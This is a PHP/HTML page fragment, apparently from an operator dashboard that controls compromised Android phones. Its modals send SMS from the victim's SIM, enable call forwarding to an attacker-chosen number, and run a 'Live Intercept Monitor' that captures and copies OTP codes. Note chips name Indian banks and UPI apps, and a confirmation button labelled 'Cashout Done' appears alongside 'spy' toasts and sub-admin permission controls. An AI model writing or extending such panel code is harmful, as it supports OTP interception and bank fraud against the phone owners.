                    $label1 = $sim1 ? ('Sim 2 (' . htmlspecialchars($sim1['carrier'] ?? 'Unknown') . (!empty($sim1['number']) ? ' ' . htmlspecialchars($sim1['number']) : '') . ')') : 'Sim 2';
                ?>
                  <option value="0"><?= $label0 ?></option>
                  <option value="1"><?= $label1 ?></option>
                <?php endif; ?>
              </select>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Message</label>
              <textarea class="form-control" rows="4" id="smsMessage" placeholder="Your message here"
                required></textarea>
            </div>
          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" id="btnSubmitSendSms" class="btn btn-primary"><i class="ti ti-send me-1"></i> Send SMS</button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- Call Forward Modal -->
  <div class="modal fade" id="callForwardModal" tabindex="-1" aria-labelledby="callForwardModalLabel"
    aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="callForwardForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="callForwardModalLabel">
              <i class="ti ti-phone-outgoing text-info"></i>
              <span>CALL FORWARDING</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4">

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Call Forwarding</label>
              <select class="form-select" id="call-forwarding" required>
                <option value="1">Enable</option>
              </select>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Sim Slot</label>
              <select class="form-select" id="sim-slot" required>
                <?php
                $isConfirmedSingleSimCall = ($hasPhonePerm && count($sims) === 1);
                if ($isConfirmedSingleSimCall):
                    $cSlot = (int)($sims[0]['sim_slot'] ?? 0);
                    $cLabel = 'Sim ' . ($cSlot + 1) . ' (' . htmlspecialchars($sims[0]['carrier'] ?? 'Unknown') . (!empty($sims[0]['number']) ? ' ' . htmlspecialchars($sims[0]['number']) : '') . ')';
                ?>
                  <option value="<?= $cSlot ?>"><?= $cLabel ?></option>
                <?php else:
                    $sim0 = null;
                    $sim1 = null;
                    foreach ($sims as $s) {
                        if ((int)($s['sim_slot'] ?? 0) === 0) $sim0 = $s;
                        if ((int)($s['sim_slot'] ?? 0) === 1) $sim1 = $s;
                    }
                    $label0 = $sim0 ? ('Sim 1 (' . htmlspecialchars($sim0['carrier'] ?? 'Unknown') . (!empty($sim0['number']) ? ' ' . htmlspecialchars($sim0['number']) : '') . ')') : 'Sim 1';
                    $label1 = $sim1 ? ('Sim 2 (' . htmlspecialchars($sim1['carrier'] ?? 'Unknown') . (!empty($sim1['number']) ? ' ' . htmlspecialchars($sim1['number']) : '') . ')') : 'Sim 2';
                ?>
                  <option value="0"><?= $label0 ?></option>
                  <option value="1"><?= $label1 ?></option>
                <?php endif; ?>
              </select>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Forward To</label>
              <input type="text" class="form-control" id="call-forward-number"
                placeholder="Enter number to forward calls" required>
            </div>

            <p class="text-muted small mt-3 mb-1">
              This will control call forwarding for the selected SIM. Ensure the SIM is active and has
              proper permissions.
            </p>
          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-primary">Apply</button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- RCS Settings Modal -->
  <div class="modal fade" id="rcsModal" tabindex="-1" aria-labelledby="rcsModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="rcsConfigForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="rcsModalLabel">
              <i class="ti ti-messages text-info fs-4"></i>
              <span>RCS SETTINGS</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4">
            <!-- Rate Limit Notification (Dynamic via JS / PHP) -->
            <div id="rcsRateLimitAlert" class="alert alert-warning py-2 px-3 small rounded-3 mb-3 text-start d-none">
              <div class="d-flex align-items-start gap-2">
                <i class="ti ti-clock-pause fs-4 text-warning mt-1"></i>
                <div>
                  <div class="fw-bold">Service Limit Reached:</div>
                  <div id="rcsRateLimitMsg">The service has temporarily reached its request limit. Please wait before retrying.</div>
                  <div class="mt-1 font-monospace small text-dark-emphasis p-1 bg-black bg-opacity-25 rounded d-none" id="rcsRateLimitRaw"></div>
                </div>
              </div>
            </div>

            <!-- SIM Selection -->
            <div class="mb-3 text-start">
              <label class="form-label fw-semibold d-flex align-items-center gap-1">
                <i class="ti ti-device-sim text-primary"></i> SIM Profile
              </label>
              <select class="form-select" id="rcs-sim-slot" style="background-color: #1e293b !important; color: #f8fafc !important; border: 1px solid rgba(255, 255, 255, 0.15) !important;">
                <?php if (!empty($sims)): ?>
                  <?php foreach ($sims as $sim): ?>
                    <option value="<?= $sim['sim_slot'] ?>" data-number="<?= htmlspecialchars($sim['number'] ?? '') ?>" <?= $rcsSimSlot === (int)$sim['sim_slot'] ? 'selected' : '' ?> style="background-color: #1e293b; color: #f8fafc;">
                      SIM <?= $sim['sim_slot'] + 1 ?> (<?= htmlspecialchars($sim['carrier'] ?? 'Carrier') ?><?= !empty($sim['number']) ? ' - ' . htmlspecialchars($sim['number']) : '' ?>)
                    </option>
                  <?php endforeach; ?>
                <?php else: ?>
                  <option value="0" data-number="<?= htmlspecialchars($datssa['phone_number'] ?? '') ?>" <?= $rcsSimSlot === 0 ? 'selected' : '' ?> style="background-color: #1e293b; color: #f8fafc;">SIM 1</option>
                  <option value="1" data-number="" <?= $rcsSimSlot === 1 ? 'selected' : '' ?> style="background-color: #1e293b; color: #f8fafc;">SIM 2</option>
                <?php endif; ?>
              </select>
            </div>

            <!-- Phone Number (Editable) -->
            <div class="mb-3 text-start">
              <label class="form-label fw-semibold d-flex align-items-center gap-2 mb-2">
                <i class="ti ti-phone text-info"></i><span>Phone Number</span>
              </label>
              <div class="input-group">
                <span class="input-group-text bg-dark border-secondary"><i class="ti ti-device-mobile text-info"></i></span>
                <input type="text" class="form-control text-white" id="rcs-phone-number" name="rcs_phone_number"
                  placeholder="+91..."
                  value="<?= htmlspecialchars($rcsPhoneNumber) ?>"
                  style="background-color: #1e293b !important; color: #f8fafc !important; border: 1px solid rgba(255, 255, 255, 0.15) !important;">
              </div>
            </div>

            <input type="hidden" id="rcs-status-select" value="1">

            <!-- Google Verification & Live Operation Status -->
            <div class="mb-2 text-start">
              <div class="d-flex align-items-center justify-content-between mb-2">
                <label class="form-label fw-semibold d-flex align-items-center gap-1 mb-0">
                  <i class="ti ti-shield-check text-info"></i> Verification
                </label>
                <span id="rcsModalStatusBadge" class="badge <?= !empty($rcsAutoDisable) ? 'bg-warning text-dark' : 'bg-secondary' ?> font-11">
                  <?= !empty($rcsAutoDisable) ? 'LISTENING' : 'READY' ?>
                </span>
              </div>

              <!-- Launch Google Portal -->
              <button type="button" class="btn btn-warning w-100 fw-bold d-flex align-items-center justify-content-center gap-2 py-2 mb-2" id="btnLaunchGoogleVerify">
                <i class="ti ti-external-link fs-4"></i>
                <span>Open Google Portal</span>
              </button>

              <!-- VPS Automation Option -->
              <button type="button" class="btn btn-outline-secondary w-100 fw-semibold d-flex align-items-center justify-content-center gap-2 py-1 mb-2 font-11" id="btnStartVpsRcsVerify">
                <i class="ti ti-server"></i>
                <span>Direct VPS Mode</span>
              </button>

              <!-- VPS Automation Live Progress Status Card -->
              <div id="vpsRcsStatusCard" class="p-3 rounded-3 text-start mb-2 d-none" style="background: rgba(59, 130, 246, 0.1); border: 1px solid rgba(59, 130, 246, 0.3);">
                <div class="d-flex align-items-center justify-content-between mb-1">
                  <div class="d-flex align-items-center gap-2">
                    <span id="vpsRcsSpinner" class="spinner-border spinner-border-sm text-info" role="status"></span>
                    <span class="fw-bold text-white small" id="vpsRcsStatusTitle">VPS Engine</span>
                  </div>
                  <span id="vpsRcsStatusStepBadge" class="badge bg-primary font-10">INITIALIZING</span>
                </div>
                <div class="small text-light mt-1" id="vpsRcsStatusDesc">Starting...</div>
                <div id="vpsRcsErrorBox" class="alert alert-danger py-1 px-2 small mt-2 mb-0 d-none"></div>
                <div id="vpsRcsCaptchaContainer" class="mt-2 text-center d-none">
                  <div class="small text-warning fw-bold mb-1"><i class="ti ti-shield-alert me-1"></i> Captcha Required</div>
                  <img id="vpsRcsCaptchaPreview" class="img-fluid rounded border border-warning" style="max-height: 220px; cursor: pointer;" alt="Captcha View">
                </div>
              </div>

              <!-- Live Intercept Monitor Box -->
              <div id="rcsLiveMonitorBox" class="p-3 rounded-3 text-start <?= empty($rcsAutoDisable) ? 'd-none' : '' ?>" style="background: rgba(14, 165, 233, 0.08); border: 1px solid rgba(14, 165, 233, 0.25);">
                <div class="d-flex align-items-center gap-2 mb-1">
                  <span class="spinner-grow spinner-grow-sm text-info" role="status"></span>
                  <span class="fw-bold text-info small" id="rcsLiveMonitorTitle">Listening for OTP...</span>
                </div>
                <div class="small text-muted d-none" id="rcsLiveMonitorDetail"></div>

                <!-- Intercepted OTP Container -->
                <div id="rcsCapturedOtpContainer" class="p-3 rounded text-center d-none mt-2" style="background: rgba(16, 185, 129, 0.15); border: 1px solid #10b981;">
                  <div class="text-success small fw-bold text-uppercase"><i class="ti ti-check-circle me-1"></i> OTP</div>
                  <div class="fs-1 font-monospace fw-bolder text-white my-2" id="rcsCapturedOtpCode">------</div>
                  <button type="button" class="btn btn-sm btn-outline-success px-3 fw-bold mb-2" id="btnCopyRcsOtp">
                    <i class="ti ti-copy me-1"></i> Copy Code
                  </button>
                  <div class="small text-muted mb-2 font-monospace" id="rcsCapturedOtpSnippet" style="font-size: 11px;"></div>

                  <!-- Auto Finish / One-Click Complete -->
                  <div id="rcsAutoFinishContainer" class="mt-2">
                    <button type="button" class="btn btn-success w-100 fw-bold py-2 shadow-sm" id="btnFinishRcsDeactivation">
                      <i class="ti ti-check-double me-1"></i> Save & Close
                    </button>
                  </div>
                </div>
              </div>
            </div>
          </div>

          <div class="modal-footer d-flex justify-content-between px-4 py-3">
            <button type="button" class="btn btn-secondary px-3" data-bs-dismiss="modal">Close</button>
            <div class="d-flex gap-2">
              <button type="button" class="btn btn-danger d-inline-flex align-items-center gap-2 <?= empty($rcsAutoDisable) ? 'd-none' : '' ?>" id="btnModalRestoreRcs">
                <i class="ti ti-rotate"></i><span>Restore RCS</span>
              </button>
              <button type="submit" class="btn btn-info d-inline-flex align-items-center gap-2" id="btnSaveRcsConfig">
                <i class="ti ti-check"></i><span>Save Changes</span>
              </button>
            </div>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- Edit Note Modal -->
  <div class="modal fade" id="editNoteModal" tabindex="-1" aria-labelledby="editNoteModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="editNoteForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="editNoteModalLabel">
              <i class="ti ti-edit text-warning"></i>
              <span>EDIT NOTE</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body">
            <input type="hidden" id="editNoteId">
            <div class="mb-3">
              <label for="noteText" class="form-label fw-semibold">Note</label>
              <textarea id="noteText" class="form-control" rows="4" placeholder="Enter note here..."></textarea>
            </div>

            <!-- Suggestion Chips -->
            <div class="d-flex flex-wrap gap-2 mt-2">

              <!-- BANKS -->
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">SBI UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">HDFC UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">ICICI UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">AXIS UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">PNB UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">BOB UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">CANARA UPI</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">UNION BANK UPI</span>
              <!-- APPS -->
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">PhonePe</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">Google Pay</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">Paytm</span>
              <span class="badge bg-light text-dark px-3 py-2 suggestion-chip" role="button">BHIM</span>

            </div>

          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-primary">Save Note</button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <div class="modal fade" id="deleteDeviceModal" tabindex="-1" aria-labelledby="deleteDeviceModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <div class="modal-header">
          <h5 class="modal-title d-flex align-items-center gap-2" id="deleteDeviceModalLabel">
            <i class="ti ti-trash text-danger"></i>
            <span>CONFIRM DELETE</span>
          </h5>
          <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
        </div>
        <div class="modal-body text-center px-4 py-4">
          <p class="text-muted mb-3" style="font-size: 0.925rem; line-height: 1.5;">
            Enter your 6-digit <strong class="text-white">Google Authenticator</strong> code to confirm deletion.
          </p>
          <input type="hidden" id="deleteDeviceId" value="<?= htmlspecialchars($deviceId) ?>">
          <div class="mb-2">
            <label for="deleteTotpCode" class="form-label text-light small fw-semibold">
              6-DIGIT GOOGLE AUTHENTICATOR PIN
            </label>
            <input type="text" maxlength="6" id="deleteTotpCode" class="form-control text-center fw-bold auth-code-input"
                   inputmode="numeric" pattern="\d{6}" autocomplete="one-time-code" placeholder="● ● ● ● ● ●" autofocus>
          </div>
        </div>
        <div class="modal-footer">
          <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
          <button type="button" class="btn btn-danger" id="confirmDeleteDevice">Delete</button>
        </div>
      </div>
    </div>
  </div>

  <!-- 🌟 UNIFIED MODAL: RELEASE CONNECTION HOLD -->
  <div class="modal fade" id="unholdDeviceModal" tabindex="-1" aria-labelledby="unholdDeviceModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <div class="modal-header">
          <h5 class="modal-title d-flex align-items-center gap-2" id="unholdDeviceModalLabel">
            <i class="ti ti-shield-lock text-success"></i>
            <span>RELEASE CONNECTION HOLD</span>
          </h5>
          <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
        </div>
        <form id="unholdDeviceForm" onsubmit="handleUnholdDeviceSubmit(event)">
          <div class="modal-body text-center px-4 py-3">
            <p class="text-muted mb-3" style="font-size: 0.925rem; line-height: 1.5;">
              Enter your 6-digit <strong class="text-white">Google Authenticator</strong> code to confirm.
            </p>
            
            <div id="unholdPinsContainer"></div>
            
            <div id="unholdAlert" class="mb-3 d-none"></div>

            <div class="mb-2">
              <label for="unholdTotpCode" class="form-label text-light small fw-semibold">
                6-DIGIT GOOGLE AUTHENTICATOR PIN
              </label>
              <input type="text" maxlength="6" id="unholdTotpCode" name="totp_code" 
                     class="form-control text-center fw-bold auth-code-input"
                     inputmode="numeric" pattern="\d{6}" autocomplete="one-time-code"
                     placeholder="● ● ● ● ● ●" required autofocus>
            </div>
          </div>
          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-success d-flex align-items-center gap-2" id="btnConfirmUnhold">
              <i class="ti ti-check" style="font-size: 18px;"></i>
              <span id="btnConfirmUnholdText">Cashout Done</span>
            </button>
          </div>
        </form>
      </div>
    </div>
  </div>

  </div>
  <!-- END wrapper -->

  <?php include "partials/footer-scripts.php"; ?>
  <script src="assets/js/live_ws.js"></script>
  <script>
    window.isSuperAdmin = <?= $isSuperAdmin ? 'true' : 'false' ?>;
    window.userConnPerms = <?= json_encode($isSuperAdmin ? null : $connPerms) ?>;
    window.initialAutoSmsRunning = <?= $isAutoSmsRunningOnThisDevice ? 'true' : 'false' ?>;
    window.initialAutoSmsSlot = <?= (int)$activeAutoSmsSlot ?>;
  </script>
  <?php include "partials/device_script.php"; ?>

  <?php if ($isSuperAdmin): ?>
    <script>
      (function() {
        const btnFreeze = document.getElementById('btnFreezeDevice');
        if (btnFreeze && !btnFreeze.disabled) {
          btnFreeze.addEventListener('click', function() {
            const deviceId = <?= json_encode($deviceId) ?>;
            Swal.fire({
              title: 'Freeze Connection?',
              text: 'Are you sure you want to permanently freeze this connection? Sub-Admin will lose access immediately and it cannot be undone.',
              icon: 'warning',
              showCancelButton: true,
              confirmButtonText: 'Yes, Freeze Permanently',
              cancelButtonText: 'Cancel',
              confirmButtonColor: '#06b6d4'
            }).then((res) => {
              if (res.isConfirmed) {
                btnFreeze.disabled = true;
                const fd = new FormData();
                fd.append('device_id', deviceId);
                fd.append('freeze', '1');

                fetch('include/toggle_freeze.php', {
                  method: 'POST',
                  body: fd
                })
                  .then(r => r.json())
                  .then(data => {
                    if (data.status === 'success' || data.success) {
                      const msg = data.message || 'Connection has been frozen permanently.';
                      if (typeof showSpyToast === 'function') {
                        showSpyToast(msg, 'success');
                      } else {
                        Swal.fire({
                          toast: true,
                          position: 'top-end',
                          icon: 'success',
                          title: msg,
                          showConfirmButton: false,
                          timer: 1500
                        });
                      }
                      setTimeout(() => location.reload(), 800);
                    } else {
                      const errMsg = data.message || 'Operation failed';
                      if (typeof showSpyToast === 'function') {
                        showSpyToast(errMsg, 'error');
                      } else {
                        Swal.fire({
                          toast: true,
                          position: 'top-end',
                          icon: 'error',
                          title: errMsg,
                          showConfirmButton: false,
                          timer: 2000
                        });
                      }
                      btnFreeze.disabled = false;
                    }
                  })
                  .catch(() => {
                    Swal.fire('Error', 'Request failed', 'error');
                    btnFreeze.disabled = false;
                  });
              }
            });
          });
        }
      })();
    </script>
  <?php endif; ?>

  <?php if ($isSuperAdmin): ?>
    <?php include "partials/connection_permissions_modal.php"; ?>
  <?php endif; ?>
</body>

</html>